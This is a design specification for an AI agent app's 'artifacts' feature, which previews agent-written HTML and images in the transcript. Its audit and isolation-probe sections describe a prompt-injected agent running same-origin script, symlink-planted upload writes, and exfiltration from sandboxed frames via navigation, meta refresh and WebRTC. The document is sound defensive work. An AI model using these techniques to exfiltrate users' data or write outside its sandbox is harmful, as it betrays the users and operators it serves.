# 008 — Artifacts: files the agent produces, previewed and downloadable

**Status**: in progress
**Requested by**: Damien Degois
**Date**: 2026-12-09

## Problem

An investigation often ends with a deliverable: an HTML report, a timeline chart, a CSV of
affected pods, a diagram. Today the agent can write such a file into the conversation workdir,
but nobody can see it: the transcript only shows the agent's text, and the only file route
(`GET /sessions/{id}/attachments/{name}`) is owner-only and built for upload thumbnails.

The audit of that route also found two pre-existing flaws that an artifact feature would make
worse:

- **Same-origin script from the workdir.** The attachment route serves any flat file of the
  workdir, not only uploads, inline and with its guessed type (`sessions.py:785`,
  `attachments.py:63`). The upload allowlist includes `html`, `svg` and `js` (`config.py:302`).
  A prompt-injected agent can write `/workdir/x.html` plus `/workdir/x.js` and put a link to the
  first in its answer. Markdown links open in a new tab (`MarkdownContent.tsx:80`), on the app
  origin, with the session cookie. The prod CSP is `script-src 'self'`, and the `.js` file is
  served from `'self'`, so it runs with the user's rights (connectors included). Found by code
  reading, not exploited live.
- **Symlink-following upload write.** `write_attachment` opens the target with a plain
  `open(path, "wb")` (`attachments.py:104`) in a directory the sandbox can write. A dangling
  symlink planted at the slugified name makes the backend write the upload to any path its uid
  can reach.

## Solution

When a turn ends, every file the agent wrote into `/workdir/artifacts/` during that turn
appears in the transcript as an artifact card, right after the agent's reply. An HTML artifact
renders in an isolated frame inside the card; an image shows inline; any artifact can be opened
full screen or downloaded. The card stays after a reload, shows the file as it was at the end of
that turn even if a later turn rewrites it, and is visible to everyone who can read the
conversation, share-link viewers included.

An artifact's inline scripts run in an opaque origin: they can draw charts and react to clicks,
but they cannot reach the Inkwest API or read the session cookie. They **can** send data out of
the user's browser through WebRTC (UDP to any host, no CSP directive blocks it in Chromium): an
accepted risk, see Decisions. HTML and CSS alone send nothing. Opening an artifact URL outside a
frame downloads it instead of rendering it, because only the app page's CSP stops a rendered
artifact from navigating itself to another site (probe below).

## Scope

- System prompt line (sandbox on, all engines): deliverables go to `/workdir/artifacts/`.
- Engine-agnostic capture at turn end: snapshot new or modified files of `/workdir/artifacts/`
  into a backend-only directory, record them as one `session_event` system row, push a live
  `artifacts` ChatEvent to the turn's subscribers.
- `GET /api/sessions/{id}/artifacts/{artifact_id}/{name}`: read access (owner, participant,
  admin), isolation headers on every response, inline only when the browser loads it as a frame
  or an image (`Sec-Fetch-Dest`), attachment disposition otherwise or with `?download=1`.
- Artifact card in the transcript: HTML in a sandboxed iframe, image inline, everything else as
  a download chip; full screen and download actions.
- Fix of both pre-existing flaws above, in its own MR, shipped first.
- Artifacts on the public share page (`/shared/:token`), in the first release.

## Isolation probe (2026-12-09)

Headless Firefox and Chromium (Playwright 1.65.0), app on `127.0.0.1` with the prod CSP, a
second site on `localhost`, artifact served with the AC5 headers inside
`<iframe sandbox="allow-scripts">`:

| Attempt from the artifact | In the app's iframe | Opened top-level |
|---|---|---|
| read `document.cookie` | SecurityError | SecurityError |
| read `window.parent.document` | SecurityError | n/a |
| `fetch('/api/me')` | blocked | blocked |
| `window.top.location = <other site>` | SecurityError | **reaches other site** |
| `location.href = <other site>?d=…` | blocked | **reaches other site** |
| `<meta http-equiv=refresh>` to other site | blocked | **reaches other site** |
| `window.open(<other site>)` | blocked | blocked |
| `RTCPeerConnection` + STUN to other host | **UDP sent** (Firefox 5, Chromium 1 packets) | not measured |
| HTML/CSS fetches (`img`, `link` prefetch/preload/stylesheet, CSS `url()`, `@import`, SVG `image`, `video`, `form`) | none sent | not measured |

- The iframe request carries the `SameSite=Lax` session cookie and `Sec-Fetch-Dest: iframe`;
  a top-level open sends `Sec-Fetch-Dest: document`.
- Rerun with a permissive parent CSP: the in-frame self-navigation and the meta refresh both
  reach the other site. What blocks them is the app page's `frame-src`, inherited from
  `default-src 'self'`, not the artifact's own headers. A script-free artifact would leak the
  same way through meta refresh.
- WebRTC rows (phase 2 review, rerun with a no-CSP control that leaked 7 HTTP requests and UDP):
  `sandbox` without `allow-scripts` sends nothing; with `allow-scripts`, ICE gathering reaches
  any STUN host. `webrtc 'block'` is ignored by Chromium. DNS resolution was not measured.

## Out of scope

- A dedicated `create_artifact` tool. All three engines already write files to `/workdir`.
- Artifacts without the sandbox (no workdir to scan).
- Editing an artifact from the UI, version history UI, diffing two versions.
- Zip download of all artifacts.
- In-frame PDF preview: Chrome refuses to render a PDF in a sandboxed context. PDFs are
  download only, like every non-previewable type.
- A separate artifact origin (`artifacts.<domain>`): needs DNS, certificate and an ALB rule. The
  CSP `sandbox` directive gives the same opaque origin; revisit if an audit asks for it.
- Re-scanning older turns: capture is per turn, from now on.
- External script hosts. Inline scripts only; if a CDN is ever needed, `cdnjs.cloudflare.com`
  (curated libraries, exact version in the path, published SRI hashes; unlike jsDelivr or unpkg,
  nobody can publish arbitrary code to it).
- Rendering an artifact as a top-level page (new tab): only the app page's CSP keeps a rendered
  artifact from navigating its data away.
- Isolation in the Vite dev server: the app CSP is only set by the combined prod image.

## Acceptance criteria

- [ ] **AC1** Given the sandbox is on, when a turn (claude-cli, opencode or inkwest-agent) writes
  `/workdir/artifacts/report.html`, then after the turn the transcript shows an artifact card
  for `report.html` after the agent's reply, and the HTML renders in the card's iframe.
- [ ] **AC2** The card from AC1 is still there after a page reload, for the owner and for an
  accepted participant.
- [x] **AC3** A participant watching the turn live sees the card appear without reloading.
- [x] **AC4** Given turn N captured `report.html` and turn N+1 rewrites it, then turn N+1 gets
  its own card and turn N's card still serves turn N's bytes.
- [x] **AC5** Every response of the artifact route carries `Content-Security-Policy` with
  `sandbox allow-scripts`, `default-src 'none'`, `script-src 'unsafe-inline'` (no host),
  `connect-src 'none'` and `frame-ancestors 'self'` (plus the configured frontend origins, the
  ones CORS already trusts, so the cross-origin Vite dev server can frame it), plus
  `X-Frame-Options: SAMEORIGIN` and
  `X-Content-Type-Options: nosniff`, whatever the content type, in dev and in prod.
- [x] **AC6** In the prod image, in Firefox and Chromium, script inside an HTML artifact rendered
  in its card cannot read `document.cookie`, cannot access `window.parent.document`, cannot
  `fetch('/api/me')`, and neither `location.href`, `window.top.location`, `window.open` nor a
  `<meta http-equiv=refresh>` reaches another site (the probe table above, as a test).
- [x] **AC7** The response is `Content-Disposition: inline` only when `Sec-Fetch-Dest` is
  `iframe` or `image` and `?download=1` is absent; every other case (top-level `document`,
  header missing, `?download=1`) gets `attachment` with the artifact's sanitized file name.
- [x] **AC8** The route answers 401 without a session, 403 to a user with no read access, 404
  for an unknown session, artifact id or name, and 404 for a name with a path separator or a
  dot segment.
- [x] **AC9** Capture skips, and logs, each of: a symlink, a non-regular file, a dotfile, a
  subdirectory, a file over `artifact_max_bytes`, an extension outside the allowlist, files
  beyond `artifact_max_per_turn`. When `/workdir/artifacts` itself is a symlink, nothing is
  captured and nothing outside the workdir is read.
- [x] **AC10** The `Content-Type` of an artifact comes from its extension through a fixed map,
  never from its content.
- [x] **AC11** Artifact rows are not sent to the model (`get_session_messages` leaves them out)
  and do not break compaction or the alternation of the message window.
- [x] **AC12** A turn that errors or is cancelled still captures the files written before it
  stopped.
- [x] **AC13** With the sandbox off, the prompt has no artifact line and no capture runs.
- [x] **AC14** Deleting the conversation removes its artifact files; the route then answers 404.
- [x] **AC15** An SVG artifact renders through `<img>` (its scripts never run); a PDF or any
  other non-previewable type shows a download chip with name and size.
- [x] **AC16** The HTML preview iframe loads lazily, has `sandbox="allow-scripts"` without
  `allow-same-origin`, and the card offers full screen (in-app modal, same iframe attributes)
  and download.
- [x] **AC17** The attachment route (`GET /sessions/{id}/attachments/{name}`) answers with
  `Content-Security-Policy: sandbox; default-src 'none'; img-src 'self' data:` and
  `X-Content-Type-Options: nosniff`, and with `Content-Disposition: attachment` for anything
  that is not a raster image. An agent-written `x.html` that loads `x.js` from the same
  directory no longer runs script on the app origin; thumbnails still render.
- [x] **AC18** `write_attachment` never follows a symlink at its target name: it creates the
  file exclusively (`O_CREAT | O_EXCL | O_NOFOLLOW`) relative to a workdir fd opened with
  `O_NOFOLLOW`, and a planted symlink at the slugified name leaves the symlink target untouched.
- [x] **AC21** The attachment route reads the file from the descriptor it opened with
  `O_NOFOLLOW | O_NONBLOCK` and never reopens it by name: a file swapped for a symlink after the
  name check is not served, a FIFO fails at once instead of blocking a worker, and a file over
  `attachment_max_bytes` answers 404. (Found by the phase 1 review: the old check-then-open served
  a backend secret through a swapped symlink.)
- [x] **AC19** A share-link viewer sees the artifact cards of the shared conversation through a
  per-artifact signed URL (share link id + artifact id, HMAC, never the share token) carrying the
  AC5 headers and the AC7 disposition rule; a revoked or unknown link, a bad signature or an
  archived conversation answers 404, and no artifact URL the server emits contains the token.
- [x] **AC20** The app page CSP (`main.py` security middleware) keeps `frame-src` at `'self'`
  or narrower (today inherited from `default-src 'self'`); a test fails if either widens.

## Phases

### Phase 1 — Close the existing holes (own MR, merged before phase 2 starts)
- Work: isolation and download headers on the attachment GET; exclusive, no-follow attachment
  write. Tests for both, including an agent-written `.html` + `.js` pair.
- **Covers**: AC17, AC18, AC21
- **Data model impact**: none
- **DoD**: `pytest tests/ -k attachment` green, including a test that plants a dangling symlink
  at the upload name and asserts its target does not exist after the upload; a headless browser
  opening an agent-written `x.html` that loads `x.js` sees the script blocked; existing
  thumbnail tests and `npm test -- --run` green.

### Phase 2 — Capture and serve
- Work: settings (`artifact_max_bytes`, `artifact_max_per_turn`, extension allowlist and
  content-type map); prompt line gated on `sandbox_enabled`; capture function in a new
  `services/artifacts.py` (symlink-safe read of `/workdir/artifacts/` via the
  `open_workdir_dir` pattern, regular files with `ctime_ns >= turn start`, copy to
  `<session_dir>/artifacts/<artifact_id>/<name>`, outside every bind mount); hook in
  `turn_runner._run` before the terminal `done` is emitted and in its error/cancel path; one
  `session_event` row (`subject='artifacts'`, `action='created'`, payload = file list) on its own
  DB session; `artifacts` ChatEvent; the artifact route.
- **Covers**: AC4, AC5, AC7, AC8, AC9, AC10, AC11, AC12, AC13, AC14, AC20
- **Data model impact**: none (system row with JSON content, files on disk)
- **DoD**: `pytest tests/ -v` green with tests per skipped case of AC9, the AC4 rewrite case,
  the AC8 status matrix, the AC5 header set asserted on HTML, SVG, CSV and PNG responses, the
  AC7 disposition per `Sec-Fetch-Dest` value, and the AC20 CSP guard;
  `pre-commit run --all-files` green.

### Phase 3 — Artifact card
- Work: `ArtifactCard` rendered for `session_event` rows with `subject === 'artifacts'` and on
  the live `artifacts` event; iframe for HTML, `<img>` for raster and SVG, chip for the rest;
  full screen modal, download link (`?download=1`).
- **Covers**: AC1, AC2, AC3, AC6, AC15, AC16
- **Data model impact**: none
- **DoD**: vitest covers card rendering per type and the live event; a headless browser run on
  a dev stack with the sandbox shows AC1/AC2 for each of the three engines; the AC6 probe
  artifact, run against the combined prod image in Firefox and Chromium, reproduces the
  "In the app's iframe" column of the probe table.

### Phase 4 — Share page (first release)
- Work: token-scoped artifact route under `/api/shared/{token}/artifacts/...`, same headers;
  cards on the `/shared/:token` page.
- **Covers**: AC19
- **Data model impact**: none
- **DoD**: pytest for valid, revoked and unknown tokens; headless check of a card on the share
  page.

## Data model impact (summary)

None. Artifacts are recorded as `role='system'` `session_event` rows (JSON content, already
excluded from the model context) and stored as files under `<session_dir>/artifacts/`, removed
with the session directory on delete.

## Open questions

None.

## Decisions

- Capture by file ctime against the turn's start, not by parsing tool calls: one code path for
  three engines with three tool formats. ctime, not mtime: the kernel sets it, so `tar x`,
  `cp -p` or `touch -d` cannot hide a file from capture or replay it every turn. A file
  touched but unchanged gets a new card; harmless.
- Snapshot into a backend-only directory instead of serving from the workdir: the sandbox can
  rewrite or swap anything in `/workdir`, and per-turn cards must stay stable (AC4).
- One `session_event` row per turn instead of the `attachments` column of the assistant row:
  the turn runner owns no assistant row id, and system rows already stay out of the model
  context and show on the share page.
- Gated on `sandbox_enabled`, no extra flag.
- Read access follows `check_session_access` (owner, accepted participant, admin), unlike the
  owner-only attachment route: participants see the transcript, so they see its artifacts.
- The iframe loads the route URL, not `srcdoc` or a blob URL: both inherit the app CSP
  (`script-src 'self'`) and would block an artifact's inline scripts. The probe shows the
  cookie rides the frame request, so no signed URL is needed.
- Inline scripts kept after the phase 2 review measured the WebRTC leak (answer of 2026-12-09):
  a prompt-injected agent can exfiltrate through the viewer's browser, past the sandbox egress
  allowlist. Accepted; dropping `allow-scripts` from the artifact CSP closes it if that changes.
- Inline scripts allowed, no external host (answer of 2026-12-09). Charts mean the agent inlines
  the library; the 10 MiB cap leaves room.
- Phase 1 is its own MR, merged first (answer of 2026-12-09): it closes a hole that exists today.
- Share page artifacts ship in the first release (answer of 2026-12-09).
- Share-page artifact URLs are signed per artifact, not token-scoped (answer of 2026-12-10): an
  artifact's script can read its own frame URL (measured, Firefox and Chromium) and, through the
  accepted WebRTC leak, would carry the share token out, i.e. read access to the whole
  conversation and its later turns. A signed URL only grants the artifact it names, which the
  script already holds.
- Artifact `frame-ancestors` adds the CORS-trusted frontend origins (`frontend_url` /
  `cors_origins`): the dev SPA on :3000 frames the API on :8000; same origin in prod, so no
  change there. Browsers ignore `X-Frame-Options` when `frame-ancestors` is present.
- Defaults: `artifact_max_bytes` 10 MiB, `artifact_max_per_turn` 20, allowlist `html, htm, svg,
  png, jpg, jpeg, gif, webp, pdf, csv, tsv, json, md, txt, log, yaml, yml, xml`.
